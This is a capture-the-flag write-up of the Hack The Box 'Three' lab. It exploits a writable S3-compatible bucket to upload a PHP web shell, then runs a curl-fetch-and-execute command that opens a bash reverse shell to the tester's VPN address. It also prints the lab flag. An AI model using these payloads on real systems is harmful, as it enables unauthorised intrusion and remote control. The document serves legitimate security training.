# ☁️ Hack The Box – Three Write-up

**Platform:** Hack The Box  
**Machine:** Three  
**Difficulty:** Easy  
**Category:** Starting Point – Tier 1  
**Operating System:** Linux  
**Author:** Ajay M  
**Status:** Completed ✅

🔗 **Achievement:** [HTB Three Achievement](https://labs.hackthebox.com/achievement/machine/2309631/489)

---

## 🎯 Introduction

Three is an introductory Hack The Box machine that focuses on cloud storage misconfiguration and remote code execution.

The machine contains a website that uses an AWS S3-compatible bucket for cloud storage. Due to improper bucket permissions, we can enumerate the bucket, upload a PHP web shell, and execute commands through the web application.

By obtaining a reverse shell, we can access the target system and retrieve the flag.

### Learning Objectives

- Network scanning using Nmap.
- Web application enumeration.
- Hostname resolution using `/etc/hosts`.
- Virtual host and subdomain enumeration using Gobuster.
- Understanding AWS S3 buckets.
- AWS CLI configuration and usage.
- S3 bucket enumeration and file uploads.
- PHP command execution.
- Reverse shell techniques.
- Linux privilege and file enumeration.

---

## 1. 🔎 Enumeration – Nmap Scan

First, perform an Nmap scan to identify open ports and running services.

**Command:**

```bash
sudo nmap -sV <TARGET_IP>
```

**Options:**

- `-sV` – Detects service versions.
- `sudo` – Runs Nmap with elevated privileges.

**Result:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH
80/tcp open  http    Apache httpd
```

**Observation:**

Two open ports were identified:

- **Port 22 – SSH:** Used for secure remote access.
- **Port 80 – HTTP:** Hosts the target web application.

Since port 80 is open, we begin web application enumeration.

---

## 2. 🌐 Web Application Enumeration

Open the target IP address in a browser:

```text
http://<TARGET_IP>
```

The website displays a static page for a concert ticket booking service.

After reviewing the website source code, we identify that the contact form submits requests to:

```text
/action_page.php
```

Visiting the following page also confirms the use of PHP:

```text
http://<TARGET_IP>/index.php
```

### Observation

The website uses PHP for its backend.

The contact section also reveals an email address containing the domain:

```text
thetoppers.htb
```

This domain needs to be resolved to the target IP address.

---

## 3. 📝 Hostname Resolution – /etc/hosts

The `/etc/hosts` file maps hostnames to IP addresses.

Add the target domain to the hosts file.

**Command:**

```bash
echo "<TARGET_IP> thetoppers.htb" | sudo tee -a /etc/hosts
```

For example, using your current target IP:

```bash
echo "10.129.186.255 thetoppers.htb" | sudo tee -a /etc/hosts
```

Verify the entry:

```bash
cat /etc/hosts
```

Now the domain can be accessed directly:

```text
http://thetoppers.htb
```

---

## 4. 🔍 Subdomain Enumeration – Gobuster

A subdomain is an additional part of a domain name used to organize different services or applications.

For example:

```text
thetoppers.htb
s3.thetoppers.htb
```

Here, `s3` is the subdomain.

We use Gobuster to enumerate virtual hosts.

**Command:**

```bash
gobuster vhost -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://thetoppers.htb --append-domain
```

**Options:**

- `vhost` – Virtual host enumeration mode.
- `-w` – Specifies the wordlist.
- `-u` – Specifies the target URL.
- `--append-domain` – Appends the domain to discovered subdomain names.

**Important Discovery:**

```text
s3.thetoppers.htb
```

This reveals an S3-related subdomain.

### Add the Subdomain to /etc/hosts

```bash
echo "<TARGET_IP> s3.thetoppers.htb" | sudo tee -a /etc/hosts
```

Using your target IP:

```bash
echo "10.129.186.255 s3.thetoppers.htb" | sudo tee -a /etc/hosts
```

Open the subdomain:

```text
http://s3.thetoppers.htb
```

**Response:**

```json
{
  "status": "running"
}
```

This indicates that the S3-compatible service is running.

---

## 5. ☁️ AWS S3 Enumeration

### What is Amazon S3?

Amazon Simple Storage Service (S3) is an object storage service used to store and retrieve data.

S3 organizes data into containers called buckets. These buckets can contain files, images, documents, backups, and website resources.

In this machine, the S3-compatible service is exposed through the discovered subdomain.

### Step 1: Install AWS CLI

Install the AWS CLI utility on Kali Linux.

```bash
sudo apt update
sudo apt install awscli -y
```

Verify installation:

```bash
aws --version
```

### Step 2: Configure AWS CLI

Configure the AWS CLI using arbitrary credentials for this lab.

```bash
aws configure
```

Enter:

```text
AWS Access Key ID: test
AWS Secret Access Key: test
Default region name: us-east-1
Default output format: json
```

These are dummy lab credentials, not real AWS account credentials.

### Step 3: List Available S3 Buckets

Use AWS CLI to communicate with the S3-compatible endpoint.

```bash
aws --endpoint-url=http://s3.thetoppers.htb s3 ls
```

### Step 4: Enumerate the Target Bucket

List the contents of the bucket:

```bash
aws --endpoint-url=http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
```

**Discovered Contents:**

```text
index.php
.htaccess
images/
```

**Observation:**

The bucket contains website files, including `index.php`, `.htaccess`, and an `images` directory.

This suggests that the S3 bucket is being used to store the website's webroot files.

---

## 6. 🚀 Exploitation – PHP Web Shell Upload

Since the website uses PHP and the bucket appears to contain the website files, we can test whether the bucket allows uploading files that are subsequently served by the web server.

### Step 1: Create a PHP Shell

Create a file named `shell.php`.

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

This PHP script uses the `system()` function to execute an operating system command supplied through the `cmd` URL parameter.

### Step 2: Upload the PHP File

Upload the PHP file to the target S3 bucket.

```bash
aws --endpoint-url=http://s3.thetoppers.htb s3 cp shell.php s3://thetoppers.htb/
```

### Step 3: Verify Command Execution

Open the following URL in your browser:

```text
http://thetoppers.htb/shell.php?cmd=id
```

The server returns the output of the `id` command.

**Result:**

Successful command execution confirms that the uploaded PHP file is being executed by the web server.

---

## 7. 🐚 Reverse Shell

After confirming command execution, the next objective is to obtain an interactive shell.

### Step 1: Identify the HTB VPN IP

Use:

```bash
ifconfig
```

Identify the IP address associated with the `tun0` interface.

**My HTB VPN IP:**

```text
10.10.14.183
```

### Step 2: Create the Reverse Shell Script

Create a file named `shell.sh`:

```bash
nano shell.sh
```

Add the following content:

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.183/1337 0>&1
```

Save the file.

### Step 3: Start a Netcat Listener

Open another terminal and start a listener:

```bash
nc -lvnp 1337
```

This listens for an incoming connection on port `1337`.

### Step 4: Host the Shell Script

In the directory containing `shell.sh`, start a Python HTTP server:

```bash
python3 -m http.server 8000
```

This allows the target to retrieve the shell script from your Kali machine.

### Step 5: Trigger the Reverse Shell

Use the PHP command execution functionality to retrieve and execute the shell script:

```text
http://thetoppers.htb/shell.php?cmd=curl%20http://10.10.14.183:8000/shell.sh%20-o%20/tmp/shell.sh%20%26%26%20bash%20/tmp/shell.sh
```

The target downloads the script and executes it.

Check the Netcat listener.

**Result:**

An incoming connection provides an interactive shell on the target system.

---

## 8. 🏁 Flag Retrieval

After obtaining the shell, navigate to the flag location.

**Command:**

```bash
cat /var/www/flag.txt
```

**HTB Three Flag:**

```text
a980d99281a28d638ac68b9bf9453c2b
```

**Result:** Successfully retrieved the flag and completed the machine! ✅

---

## 9. 📚 Key Learnings

Through this machine, I learned:

- How to identify open ports and services using Nmap.
- How to enumerate PHP-based web applications.
- How hostname resolution works through `/etc/hosts`.
- How to perform virtual host enumeration using Gobuster.
- How AWS S3 buckets store objects.
- How to configure and use AWS CLI.
- How to enumerate S3 buckets and their contents.
- How insecure bucket permissions can expose website files.
- How PHP command execution works.
- How to obtain a reverse shell in a controlled lab environment.
- How to navigate Linux directories and retrieve flags.

---

## 10. 🛠️ Tools Used

| Tool | Purpose |
|---|---|
| Kali Linux | Penetration testing environment |
| Nmap | Network scanning |
| Gobuster | Virtual host enumeration |
| AWS CLI | S3 bucket interaction |
| Firefox | Web application testing |
| Netcat | Reverse shell listener |
| Curl | Downloading files |
| Python HTTP Server | Hosting the shell script |
| Bash | Shell execution |

---

## 🏆 Achievement

**Machine:** Three  
**Platform:** Hack The Box  
**Difficulty:** Easy  
**Tier:** Starting Point – Tier 1  
**Operating System:** Linux  
**Status:** Completed ✅

<img width="1586" height="657" alt="image" src="https://github.com/user-attachments/assets/dae95f8e-6b18-447a-a963-98d512be1637" />

<img width="1812" height="895" alt="image" src="https://github.com/user-attachments/assets/a5f94bc3-e34c-4b39-be84-9c1c409b7dec" />

<img width="1626" height="972" alt="image" src="https://github.com/user-attachments/assets/c8af7a4c-1d31-40eb-906d-8b199fa18e2f" />

<img width="1915" height="897" alt="image" src="https://github.com/user-attachments/assets/4a3af97d-7e1e-45b4-8f9f-628a5c800fb2" />

<img width="1917" height="950" alt="image" src="https://github.com/user-attachments/assets/9259e560-d8c2-4652-9c6c-edcdc45d27b5" />

<img width="1712" height="686" alt="image" src="https://github.com/user-attachments/assets/ef10ddf8-b9c9-4bc2-ae7e-11f1c176cee3" />

<img width="1261" height="495" alt="image" src="https://github.com/user-attachments/assets/763a8b22-1c16-4b3a-9c71-4f9c55a39948" />

🔗 [View My HTB Three Achievement](https://labs.hackthebox.com/achievement/machine/2309631/489)

---

*This write-up is part of my hands-on cybersecurity learning journey through Hack The Box. Created for educational purposes.*
